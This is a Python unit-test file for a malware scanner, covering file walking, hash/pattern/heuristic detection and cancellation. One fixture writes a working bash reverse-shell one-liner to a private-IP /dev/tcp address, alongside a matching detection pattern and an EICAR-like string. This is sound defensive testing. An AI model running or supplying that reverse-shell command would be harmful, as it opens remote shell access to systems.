from __future__ import annotations

import hashlib
import os
import tempfile
import threading
import unittest

from internal.scanner.scanner import MAX_FILE_SIZE, Scanner, SignatureRule


class TestScanner(unittest.TestCase):
    def test_walker_skips_symlinks_forbidden_and_oversized(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            clean = os.path.join(tmp, "clean.txt")
            with open(clean, "w", encoding="utf-8") as fh:
                fh.write("hello world")

            sub = os.path.join(tmp, "sub")
            os.mkdir(sub)
            os.symlink(tmp, os.path.join(sub, "loop_dir"))
            os.symlink(clean, os.path.join(tmp, "link.txt"))

            big = os.path.join(tmp, "huge.bin")
            with open(big, "wb") as fh:
                fh.truncate(MAX_FILE_SIZE + 1)

            res = Scanner().Scan(tmp)
            self.assertEqual(res.Status, "completed")
            self.assertEqual(res.ScannedFiles, 1)
            self.assertGreaterEqual(res.SkippedFiles, 3)
            self.assertEqual(res.InfectedCount, 0)

        err_res = Scanner().Scan("/proc")
        self.assertEqual(err_res.Status, "error")

    def test_hash_regex_and_heuristics_detection(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            eicar_like = b"X5O!P%@AP[4\\PZX54(P^)7CC)7}$EICAR-TEST"
            eicar_sha = hashlib.sha256(eicar_like).hexdigest()
            with open(os.path.join(tmp, "eicar.txt"), "wb") as fh:
                fh.write(eicar_like)

            with open(os.path.join(tmp, "rev.sh"), "w", encoding="utf-8") as fh:
                fh.write("bash -i >& /dev/tcp/10.0.0.1/4444 0>&1\n")

            with open(os.path.join(tmp, "note.txt"), "wb") as fh:
                fh.write(b"\x7fELF" + b"\x00" * 64)

            with open(os.path.join(tmp, "packed.bin"), "wb") as fh:
                fh.write(bytes(range(256)) * 3)  # entropy 8.0, size 768

            rules = [
                SignatureRule("SIG-1", "Test.EICAR", "hash", eicar_sha, "critical"),
                SignatureRule("SIG-2", "Script.RevShell", "pattern", r"/dev/tcp/[0-9.]+/[0-9]+", "high"),
            ]
            res = Scanner(rules=rules).Scan(tmp)
            self.assertEqual(res.Status, "completed")
            by_name = {f.FileName: f for f in res.Findings}

            self.assertEqual(by_name["eicar.txt"].DetectionMethod, "hash")
            self.assertEqual(by_name["rev.sh"].DetectionMethod, "pattern")
            self.assertEqual(by_name["note.txt"].DetectionMethod, "heuristic")
            self.assertEqual(by_name["note.txt"].Score, 45)
            self.assertEqual(by_name["note.txt"].Verdict, "SUSPICIOUS")
            self.assertEqual(by_name["packed.bin"].DetectionMethod, "heuristic")
            self.assertEqual(by_name["packed.bin"].Score, 30)

    def test_cancel_event_stops_scan(self) -> None:
        with tempfile.TemporaryDirectory() as tmp:
            for i in range(10):
                with open(os.path.join(tmp, f"f{i}.txt"), "w", encoding="utf-8") as fh:
                    fh.write("ok")
            ev = threading.Event()
            ev.set()
            res = Scanner().Scan(tmp, cancel_event=ev)
            self.assertEqual(res.Status, "cancelled")


if __name__ == "__main__":
    _ = unittest.main()
